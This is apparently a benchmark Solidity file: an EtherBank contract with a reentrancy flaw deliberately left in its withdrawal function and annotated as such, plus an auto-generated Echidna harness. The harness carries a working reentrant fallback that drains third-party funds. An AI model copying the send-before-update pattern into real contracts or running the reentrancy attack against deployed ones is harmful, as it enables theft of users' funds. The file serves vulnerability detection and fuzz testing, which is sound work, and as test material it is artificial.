/*
 * @source: https://github.com/seresistvanandras/EthBench/blob/master/Benchmark/Simple/reentrant.sol
 * @author: -
 * @vulnerable_at_lines: 21
 */

pragma solidity ^0.4.0;
contract EtherBank{
    mapping (address => uint) userBalances;
    function getBalance(address user) constant returns(uint) {  
		return userBalances[user];
	}

	function addToBalance() {  
		userBalances[msg.sender] += msg.value;
	}

	function withdrawBalance() {  
		uint amountToWithdraw = userBalances[msg.sender];
        // <yes> <report> REENTRANCY
		if (!(msg.sender.call.value(amountToWithdraw)())) { throw; }
		userBalances[msg.sender] = 0;
	}    
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
contract Victim {
    constructor(EtherBank s) public payable {
        require(address(s).call.value(msg.value)(bytes4(keccak256("addToBalance()"))));
    }
    function () public payable {}
}

contract EchidnaHarness {
    EtherBank public bank;
    uint256 public deposited;
    uint256 public withdrawn;
    bool internal reentered;

    constructor() public payable {
        bank = new EtherBank();

        // Use tiny wei amounts so deployment never reverts due to insufficient
        // harness balance, regardless of Echidna's configured funding level.
        uint256 victimAmount = 4;
        uint256 attackerAmount = 1;

        Victim v = (new Victim).value(victimAmount)(bank);

        require(address(bank).call.value(attackerAmount)(bytes4(keccak256("addToBalance()"))));
        deposited = attackerAmount;

        require(address(bank).balance > deposited, "SETUP: no third-party funds");
        require(bank.getBalance(address(this)) == deposited, "SETUP: deposit not recorded");
    }

    function attack() public {
        reentered = false;
        bank.withdrawBalance();
        assert(withdrawn <= deposited);
    }

    function () public payable {
        withdrawn += msg.value;
        if (!reentered && address(bank).balance >= deposited) {
            reentered = true;
            bank.withdrawBalance();
        }
    }
}
